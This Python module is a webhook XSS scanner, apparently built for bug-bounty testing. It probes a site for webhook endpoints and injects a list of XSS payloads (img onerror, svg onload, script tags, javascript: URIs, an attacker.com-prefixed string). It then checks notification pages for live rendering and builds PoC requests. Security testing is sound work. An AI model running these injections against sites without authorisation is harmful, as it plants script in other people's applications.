"""Webhook XSS scanner — callback injection and delivery tracing."""

from __future__ import annotations

import json
import re
from dataclasses import dataclass, field
from urllib.parse import urljoin, urlsplit
from uuid import uuid4

import httpx

try:
    from agents.own_payload import PayloadTester, live_count, mark, marked_call, renders
except ModuleNotFoundError:  # run with agents/ itself on the path
    from own_payload import PayloadTester, live_count, mark, marked_call, renders

try:
    from bs4 import BeautifulSoup
except ImportError:  # pragma: no cover
    BeautifulSoup = None

try:  # canonical pace owner
    from agents.rate_limiter import RateLimiter, DEFAULT_TARGET_RPS, DEFAULT_PAYLOAD_RPS
except ImportError:  # pragma: no cover - standalone script path
    try:
        from rate_limiter import RateLimiter, DEFAULT_TARGET_RPS, DEFAULT_PAYLOAD_RPS
    except ImportError:
        RateLimiter = None
        DEFAULT_TARGET_RPS = 15.0
        DEFAULT_PAYLOAD_RPS = 15.0


# Payloads for webhook notification bodies
WEBHOOK_PAYLOADS = [
    '<img src=x onerror=alert(document.domain)>',
    '<svg onload=alert(document.domain)>',
    '<script>alert(document.domain)</script>',
    '"><img src=x onerror=alert(document.domain)>',
    "javascript:alert(document.domain)",
    '<iframe src="javascript:alert(document.domain)">',
    # JSON-embedded
    '{"text": "<img src=x onerror=alert(document.domain)>"}',
    # URL-based callback XSS via referrer logging
    'https://attacker.com/"><img src=x onerror=alert(document.domain)>',
    # Email subject injection
    "=?UTF-8?Q?<img_src=x_onerror=alert(document.domain)>?=",
]

# Path/endpoint hints for webhook configuration
WEBHOOK_PATH_HINTS = [
    "/webhook", "/webhooks", "/integrations", "/notifications",
    "/api/webhook", "/api/webhooks", "/api/integrations",
    "/settings/webhooks", "/settings/integrations", "/settings/notifications",
    "/slack", "/teams", "/discord", "/zapier",
]

# Notification delivery path hints (where webhook output may render)
NOTIFICATION_PATH_HINTS = [
    "/notifications", "/inbox", "/alerts", "/activity",
    "/admin/notifications", "/dashboard/notifications",
]

# Webhook service signatures in HTML/JS
WEBHOOK_SERVICE_SIGNATURES: list[tuple[str, str]] = [
    (r"slack\.com|slack_webhook|slackbot", "slack"),
    (r"teams\.microsoft\.com|ms_teams_webhook", "microsoft-teams"),
    (r"discord\.com/api/webhooks", "discord"),
    (r"zapier\.com|hooks\.zapier", "zapier"),
    (r"hooks\.slack|incoming-webhook", "slack"),
    (r"sendgrid|twilio|mailgun|ses\.amazonaws", "email-service"),
]


@dataclass
class WebhookEndpoint:
    """A detected or inferred webhook endpoint."""
    url: str
    method: str  # POST
    payload_format: str  # json | form | url
    service: str  # slack | teams | discord | generic
    fields: dict[str, str] = field(default_factory=dict)  # Known body fields
    notification_url: str = ""  # Where output may render


@dataclass
class DeliveryTrace:
    """Result of checking if webhook payload reached a notification view."""
    delivered: bool  # this payload is in the view
    notification_url: str
    evidence: str
    live: bool  # and a browser would run it there


@dataclass
class WebhookFinding:
    type: str = "webhook"
    inject_url: str = ""
    notification_url: str = ""
    service: str = ""
    payload: str = ""
    field: str = ""
    poc: str = ""
    severity: str = "P2"
    evidence: str = ""
    note: str = ""  # e.g., "Third-party delivery — verify in-scope notification view"


class WebhookXSS(PayloadTester):
    """Tests XSS via webhook payload injection and notification delivery tracing."""

    def __init__(
        self,
        base_url: str,
        session: httpx.Client | None = None,
        rate_limit: float = DEFAULT_TARGET_RPS,
        payload_rate: float | None = None,
    ):
        self.base_url = base_url.rstrip("/")
        self.session = session or httpx.Client(
            timeout=30,
            follow_redirects=True,
            headers={"User-Agent": "XSSHunter/2.0"},
        )
        # Every hinted path is probed and every payload is injected; pace is
        # what keeps the volume polite. Read probes, payload POSTs and delivery
        # reads share the host ceiling by default; pass a lower payload_rate for
        # state-changing or fragile flows.
        self.rate_limit = rate_limit
        self.payload_rate = (
            float(payload_rate) if payload_rate is not None
            else min(rate_limit, DEFAULT_PAYLOAD_RPS)
        )
        self.limiter = RateLimiter(requests_per_second=rate_limit) if RateLimiter else None
        # Path hints that matched the host's catch-all response, so a caller can
        # tell "no endpoints" from "the host answers everything".
        self.suppressed_paths = 0
        self.payload_limiter = (
            RateLimiter(requests_per_second=self.payload_rate) if RateLimiter else None
        )

    def _host(self) -> str:
        return urlsplit(self.base_url).netloc or self.base_url

    def _pace(self) -> None:
        if self.limiter:
            self.limiter.wait_for_host(self._host())

    def _pace_payload(self) -> None:
        """Called before every payload-bearing request, not once per pair."""
        if self.payload_limiter:
            self.payload_limiter.wait_for_host(self._host())

    def scan(self, endpoints: list[WebhookEndpoint] | None = None) -> list[WebhookFinding]:
        """Inject payloads into webhook endpoints and trace notification delivery."""
        if endpoints is None:
            endpoints = self.discover_endpoints()

        findings: list[WebhookFinding] = []
        for endpoint in endpoints:
            for payload in map(mark, WEBHOOK_PAYLOADS):
                inject_ok = self._inject(endpoint, payload)
                if not inject_ok:
                    continue
                trace = self._trace_delivery(endpoint, payload)
                if not trace.live:
                    if not trace.delivered:
                        self.not_tested(f"where {endpoint.url} shows {payload[:60]}",
                                        f"accepted, but not in {trace.notification_url}")
                    continue
                findings.append(WebhookFinding(
                    inject_url=endpoint.url,
                    notification_url=trace.notification_url or endpoint.notification_url,
                    service=endpoint.service,
                    payload=payload,
                    field=list(endpoint.fields.keys())[0] if endpoint.fields else "body",
                    poc=self._build_poc(endpoint, payload),
                    severity="P1",
                    evidence=trace.evidence,
                ))
        return self._dedupe(findings)

    def discover_endpoints(self) -> list[WebhookEndpoint]:
        """Find webhook endpoints by crawling the base URL."""
        endpoints: list[WebhookEndpoint] = []
        try:
            resp = self.session.get(self.base_url)
            resp.raise_for_status()
        except Exception as exc:
            print(f"[webhook] not measured: {self.base_url} could not be read ({type(exc).__name__})")
            return endpoints

        service = self._detect_service(resp.text)
        try:
            baseline = self._catch_all_baseline()
        except Exception:  # already recorded
            return endpoints
        suppressed = 0
        failed: list[str] = []
        for path in WEBHOOK_PATH_HINTS:
            self._pace()
            url = urljoin(self.base_url, path)
            try:
                probe = self.session.get(url)
                if not self._looks_like_endpoint(probe, baseline):
                    if probe.status_code not in (404, 410):
                        suppressed += 1
                    continue
                endpoints.append(WebhookEndpoint(
                    url=url,
                    method="POST",
                    payload_format="json",
                    service=service,
                    fields={"text": "string", "message": "string"},
                    notification_url=self._infer_notification_url(),
                ))
            except Exception as exc:
                failed.append(type(exc).__name__)
        if failed:
            print(f"[webhook] {len(failed)} of {len(WEBHOOK_PATH_HINTS)} path(s) got no response "
                  f"({', '.join(sorted(set(failed)))}) and were not checked")
        if suppressed:
            # "No endpoints found" must not hide "every hint matched the
            # catch-all response", which is a different fact about the host.
            self.suppressed_paths = suppressed
            print(
                f"[webhook] {suppressed} path hint(s) matched the host's catch-all "
                "response and were not treated as endpoints"
            )
        return endpoints

    def _catch_all_baseline(self) -> tuple[int, int] | None:
        """Probe a path that cannot exist, to recognise a catch-all responder.

        An SPA that answers 200 for every path would otherwise make all of
        WEBHOOK_PATH_HINTS look like webhook endpoints, and this scanner would
        POST payloads at pages that are not webhooks at all.
        """
        self._pace()
        probe_path = f"xss-webhook-probe-{uuid4().hex[:12]}"
        try:
            probe = self.session.get(urljoin(self.base_url, probe_path))
        except Exception as exc:
            # Without this baseline a site that answers every path looks like it is all webhooks.
            self.not_tested("missing-page baseline, so no path was treated as a webhook", exc)
            raise
        if probe.status_code in (404, 410):
            return None  # the host distinguishes missing paths; trust its 404s
        return (probe.status_code, len(probe.text or ""))

    @staticmethod
    def _looks_like_endpoint(probe, baseline: tuple[int, int] | None) -> bool:
        if probe.status_code in (404, 410):
            return False
        if baseline is None:
            return True
        status, length = baseline
        if probe.status_code != status:
            return True
        # Same status as the impossible path: only a materially different body
        # is evidence of a real endpoint rather than the catch-all response.
        return abs(len(probe.text or "") - length) > max(64, length // 10)

    def _inject(self, endpoint: WebhookEndpoint, payload: str) -> bool:
        """POST payload to webhook endpoint."""
        self._pace_payload()
        body_field = next(iter(endpoint.fields), "text")
        if endpoint.payload_format == "json":
            data = json.dumps({body_field: payload})
            headers = {"Content-Type": "application/json"}
            try:
                resp = self.session.post(endpoint.url, content=data, headers=headers)
                return resp.status_code < 400
            except Exception as exc:
                self.not_tested(f"payload to {endpoint.url}: {payload[:60]}", exc)
                return False
        else:
            try:
                resp = self.session.post(endpoint.url, data={body_field: payload})
                return resp.status_code < 400
            except Exception as exc:
                self.not_tested(f"payload to {endpoint.url}: {payload[:60]}", exc)
                return False

    def _trace_delivery(self, endpoint: WebhookEndpoint, payload: str) -> DeliveryTrace:
        """Check notification views for payload presence."""
        self._pace_payload()
        notification_url = endpoint.notification_url or self._infer_notification_url()
        try:
            resp = self.session.get(notification_url)
            resp.raise_for_status()
        except Exception as exc:
            self.not_tested(f"notification view {notification_url}", exc)
            return DeliveryTrace(delivered=False, notification_url=notification_url, evidence="", live=False)

        live = renders(resp) and live_count(resp.text, payload) > 0
        own = marked_call(payload)
        found = live or payload in resp.text or bool(own) and own in resp.text
        evidence = self._snippet(resp.text, own or payload) if found else ""
        return DeliveryTrace(delivered=found, notification_url=notification_url, evidence=evidence, live=live)

    def _detect_service(self, html_text: str) -> str:
        for pattern, service in WEBHOOK_SERVICE_SIGNATURES:
            if re.search(pattern, html_text, re.IGNORECASE):
                return service
        return "generic"

    def _infer_notification_url(self) -> str:
        return urljoin(self.base_url, NOTIFICATION_PATH_HINTS[0])

    def _build_poc(self, endpoint: WebhookEndpoint, payload: str) -> str:
        field = next(iter(endpoint.fields), "text")
        body = json.dumps({field: payload})
        return f"POST {endpoint.url}\nContent-Type: application/json\n\n{body}"

    def _snippet(self, text: str, value: str, radius: int = 80) -> str:
        idx = text.find(value)
        if idx < 0:
            return text[:radius * 2].replace("\n", "\\n")
        return text[max(0, idx - radius): idx + len(value) + radius].replace("\n", "\\n")

    def _dedupe(self, findings: list[WebhookFinding]) -> list[WebhookFinding]:
        seen: set[tuple[str, str]] = set()
        out = []
        for f in findings:
            key = (f.inject_url, f.payload)
            if key not in seen:
                seen.add(key)
                out.append(f)
        return out
